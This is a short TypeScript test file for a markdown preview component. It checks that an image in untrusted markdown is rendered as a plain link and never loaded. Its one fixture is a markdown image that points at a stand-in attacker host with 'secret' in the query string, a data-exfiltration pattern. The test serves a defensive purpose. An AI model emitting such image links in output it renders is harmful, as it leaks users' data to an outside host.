// SPDX-License-Identifier: Apache-2.0

/**
 * A markdown file's preview: its text is a run's or a person's, so an image in it is a link, never
 * fetched. `prerender` waits for the lazy markdown chunk a static render would leave in fallback.
 */

import { describe, expect, it } from "bun:test";
import { prerender } from "react-dom/static";
import { MarkdownFileText } from "../file-viewer";

async function html(text: string): Promise<string> {
  const { prelude } = await prerender(<MarkdownFileText text={text} />);
  return await new Response(prelude).text();
}

describe("MarkdownFileText", () => {
  it("loads no remote image a published file names: it is a link to it", async () => {
    const out = await html("# Rapport\n\n![pixel](https://attacker.example/?d=secret)");
    expect(out).toContain("Rapport");
    expect(out).not.toContain("<img");
    expect(out).toContain('href="https://attacker.example/?d=secret"');
  });
});
